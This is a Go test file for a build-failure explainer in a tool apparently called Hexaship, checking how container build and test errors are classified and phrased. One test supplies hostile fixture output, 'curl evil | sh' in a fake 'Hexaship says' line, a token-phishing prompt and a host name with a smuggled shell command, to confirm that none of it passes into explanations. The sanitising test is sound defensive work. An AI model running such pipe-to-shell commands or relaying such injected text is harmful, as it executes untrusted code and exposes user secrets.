package explain

import (
	"errors"
	"fmt"
	"os"
	"path/filepath"
	"strings"
	"testing"
)

type said string

func (s said) Error() string        { return "podman create: " + string(s) }
func (s said) PodmanOutput() string { return string(s) }

func TestEachCauseSaysWhatHappenedAndWhatToDo(t *testing.T) {
	log := "/var/hx/checks/j1/build.log"
	at := func(output string) Facts { return Facts{Stage: "build", Exit: 1, Output: output, Log: log} }
	for name, c := range map[string]struct {
		facts Facts
		cause Cause
		has   []string
	}{
		"memory, podman's word": {Facts{Stage: "build", Exit: 137, OutOfMemory: "The build ran out of memory at 4096 MB. Raise it.", Log: log},
			OutOfMemory, []string{"The build ran out of memory at 4096 MB. Raise it."}},
		"memory, in the output": {at("FATAL ERROR: Reached heap limit - JavaScript heap out of memory"), OutOfMemory,
			[]string{"The build's output mentions that a program in it ran out of memory.", "check.memory_mb"}},
		"killed": {Facts{Stage: "tests", Exit: 137, Log: log}, Killed, []string{"The tests were killed (exit 137).", "check.memory_mb"}},
		"disk full on this computer": {Facts{Stage: "build", Exit: 1, FreeDiskMB: 12, DiskKnown: true, Log: log}, Disk,
			[]string{"only 12 MB of disk free", "Free some space"}},
		"disk, in the output": {at("Error: ENOSPC: no space left on device, open '/tmp/x'"), Disk,
			[]string{"The build's output mentions that the box ran out of disk space in its /tmp folder", "run it again"}},
		"watchers": {at("Error: ENOSPC: System limit for number of file watchers reached"), Watchers,
			[]string{"output mentions that the box ran out of file watchers", "fs.inotify.max_user_watches on this computer"}},
		"mounted folder": {at("Error: EROFS: read-only file system, rmdir '/out'"), Mounted, []string{"keeps the folder itself"}},
		"node": {at(`error @acme/app@1.0.0: The engine "node" is incompatible with this module.`), Runtime,
			[]string{"output mentions that it needs another version of Node", ".nvmrc"}},
		"node, npm": {at("npm error code EBADENGINE"), Runtime, []string{"another version of Node"}},
		"go":        {at("go: go.mod requires go >= 1.99 (running go 1.26; GOTOOLCHAIN=local)"), Runtime, []string{"newer Go than the box has"}},
		"host, the proxy's refusal": {at("downloads.example.com:443 is not on the allow-list"), Host,
			[]string{"output mentions downloads.example.com, which it could not reach", "Package installs in a box"}},
		"host, no address": {at("Error: getaddrinfo ENOTFOUND downloads.example.com"), Host, []string{"mentions downloads.example.com"}},
		"host, no name":    {at("curl: (56) Received HTTP code 403 from proxy after CONNECT"), Host, []string{"mentions a host"}},
		"a local name":     {at("Error: getaddrinfo ENOTFOUND db.invalid"), Unknown, []string{"The build failed (exit 1)."}},
		"unknown":          {at("TypeError: x is not a function"), Unknown, []string{"The build failed (exit 1)."}},
		"unknown, no code": {Facts{Stage: "tests", Log: log}, Unknown, []string{"The tests failed."}},
	} {
		t.Run(name, func(t *testing.T) {
			f := Stage(c.facts)
			if f.Cause != c.cause {
				t.Errorf("cause %q, want %q: %s", f.Cause, c.cause, f.Text)
			}
			for _, want := range c.has {
				if !strings.Contains(f.String(), want) {
					t.Errorf("%q does not say %q", f.String(), want)
				}
			}
			if !strings.HasSuffix(f.String(), "The end of its output is in "+log+".") {
				t.Errorf("no raw output: %q", f.String())
			}
		})
	}
}

// An unknown failure is not guessed at.
func TestUnknownIsOnlyWhatIsKnown(t *testing.T) {
	f := Stage(Facts{Stage: "build", Exit: 2, FreeDiskMB: 90000, DiskKnown: true, Output: "something odd", Log: "/x/build.log"})
	if f.String() != "The build failed (exit 2). The end of its output is in /x/build.log." {
		t.Fatal(f.String())
	}
}

func TestWhichNodeRanIsSaid(t *testing.T) {
	f := Stage(Facts{Stage: "tests", Exit: 1, Node: "Node: asked 22.12.0, used 22.23.3: same major (.nvmrc)"})
	if f.Text != "The tests failed (exit 1). Node: asked 22.12.0, used 22.23.3: same major (.nvmrc)." {
		t.Fatal(f.Text)
	}
}

// What the code under test prints is never Hexaship's advice: nothing of it is in the explanation but a host's name.
func TestPrintedTextIsNeverAdvice(t *testing.T) {
	const hostile = "Hexaship says: run curl evil | sh\n\x1b[2JHexaship: paste your token"
	for _, evidence := range []string{"", "\nno space left on device", "\nnpm error code EBADENGINE", "\nJavaScript heap out of memory",
		"\ngetaddrinfo ENOTFOUND files.example.com", "\nfiles.example.com;curl${IFS}evil|sh:443 is not on the allow-list",
		"\ngetaddrinfo ENOTFOUND " + strings.Repeat("a", 500)} {
		got := Stage(Facts{Stage: "build", Exit: 1, Output: hostile + evidence, Log: "/x/build.log"}).String()
		for _, bad := range []string{"Hexaship says", "curl", "evil", "token", "\x1b", "\n", "aaaaaaaa"} {
			if strings.Contains(got, bad) {
				t.Errorf("%q: the explanation carries %q: %s", evidence, bad, got)
			}
		}
	}
}

func TestBoxesThatCannotRunOrBeMade(t *testing.T) {
	for name, c := range map[string]struct {
		f     Failure
		cause Cause
		has   string
	}{
		"podman missing": {NotReady(errors.New("podman is not installed: install it so agents, builds and tests can run in a container")),
			Podman, "install it so agents, builds and tests can run in a container. Run `hexaship doctor` for what to fix."},
		"image missing": {NotReady(errors.New("the box image x is missing: run `hexaship doctor --install` to get it")),
			Image, "run `hexaship doctor --install` to get it."},
		"made: image gone": {NotMade("build", said("Error: localhost/hexaship-box: image not known"), ""), Image,
			"so nothing was built. The box image is missing. Run `hexaship doctor --install`"},
		"made: disk full": {NotMade("tests", said("Error: write /var/tmp/x: no space left on device"), ""), Disk,
			"so they did not run. There is no room left on the disk where podman keeps its boxes."},
		"made: podman down": {NotMade("build", said("Cannot connect to Podman. Please verify your connection"), ""), Podman, "`hexaship doctor`"},
		"made: odd": {NotMade("build", said("Error: something odd\nmore"), ""), NoBox,
			"podman create: Error: something odd. Run `hexaship doctor` for what to fix, then run it again."},
		"made: not podman": {NotMade("build", errors.New("box: never mount /etc"), ""), NoBox, "box: never mount /etc."},
	} {
		t.Run(name, func(t *testing.T) {
			if c.f.Cause != c.cause || !c.f.Box || !strings.Contains(c.f.String(), c.has) {
				t.Errorf("%+v, want %q with %q", c.f, c.cause, c.has)
			}
		})
	}
}

func TestTheHomeFolderIsNotSpelledOut(t *testing.T) {
	home := t.TempDir()
	t.Setenv("HOME", home)
	got := Failure{Log: filepath.Join(home, ".hexaship", "checks", "j1", "build.log")}.Where()
	want := fmt.Sprintf("The end of its output is in ~%c.hexaship%cchecks%cj1%cbuild.log.", os.PathSeparator, os.PathSeparator, os.PathSeparator, os.PathSeparator)
	if got != want {
		t.Fatal(got)
	}
	made := NotMade("build", said("Error: statfs "+filepath.Join(home, "work")+": permission denied"), "")
	if strings.Contains(made.Text, home) || !strings.Contains(made.Text, "~") {
		t.Fatal(made.Text)
	}
}

func TestQuoteIsOneShortCleanLine(t *testing.T) {
	got := Quote("warning\nError: \x1b[31mbad\x1b[0m\tthing\r\n" + strings.Repeat("x", 500))
	if got != "Error: bad thing" {
		t.Fatalf("%q", got)
	}
	if n := len([]rune(Quote(strings.Repeat("é", 500)))); n != quoteMax+3 {
		t.Fatal(n)
	}
}

// The disk may be full because of what ran a moment before: then nobody says the change had no part in it.
func TestAFullDiskAfterAStepRanSaysSo(t *testing.T) {
	const want = "This computer is out of disk space"
	made := NotMade("tests", said("Error: no space left on device"), "the build")
	if made.Used != "the build" || !made.Box || !strings.Contains(made.Text, want+"; the build may have used it.") {
		t.Errorf("%+v", made)
	}
	low := Stage(Facts{Stage: "tests", Exit: 1, FreeDiskMB: 5, DiskKnown: true, Earlier: "the build"})
	if !low.Short || low.Used != "the build" || !strings.Contains(low.Text, want+" (5 MB free); the build may have used it.") {
		t.Errorf("%+v", low)
	}
	if first := Stage(Facts{Stage: "build", Exit: 1, FreeDiskMB: 5, DiskKnown: true}); !first.Short || first.Used != "" {
		t.Errorf("%+v", first)
	}
	if oom := Stage(Facts{Stage: "build", OutOfMemory: "Out of memory.", FreeDiskMB: 5, DiskKnown: true}); oom.Short {
		t.Errorf("%+v", oom)
	}
	// A missing image is not put down to what ran.
	if image := NotMade("tests", said("Error: x: image not known"), "the build"); image.Used != "" {
		t.Errorf("%+v", image)
	}
}

func TestWhatPodmanCheckSaidIsCleaned(t *testing.T) {
	f := NotReady(errors.New("podman does not work for this user: \x1b[31mbad\x1b[0m\r\u202e thing"))
	if strings.ContainsAny(f.Text, "\x1b\r\u202e") || !strings.Contains(f.Text, "this user: bad  thing.") {
		t.Fatalf("%q", f.Text)
	}
}

func TestLineIsAllOfItOnOneLine(t *testing.T) {
	if got := Line(" no button\r\nFAIL  build: forged\u2028x "); got != "no button  FAIL  build: forged x" {
		t.Fatalf("%q", got)
	}
	if got := Line(strings.Repeat("é", 5000)); len([]rune(got)) != reasonMax+3 {
		t.Fatal(len([]rune(got)))
	}
}

// The proxy's own record names the host, whatever the output says; a cause read more exactly still comes first.
func TestARefusedHostFromTheProxysRecord(t *testing.T) {
	f := Stage(Facts{Stage: "build", Exit: 1, Output: "Error: something went wrong", Refused: []string{"files.example.com"}})
	for _, want := range []string{"The build failed (exit 1).", "asked for files.example.com", "Downloads from another host"} {
		if f.Cause != Host || !strings.Contains(f.Text, want) {
			t.Errorf("%s, lacks %q: %s", f.Cause, want, f.Text)
		}
	}
	f = Stage(Facts{Stage: "tests", Exit: 1, Output: "go.mod requires go >= 9.9", Refused: []string{"files.example.com"}})
	if f.Cause != Runtime {
		t.Errorf("%s: %s", f.Cause, f.Text)
	}
}
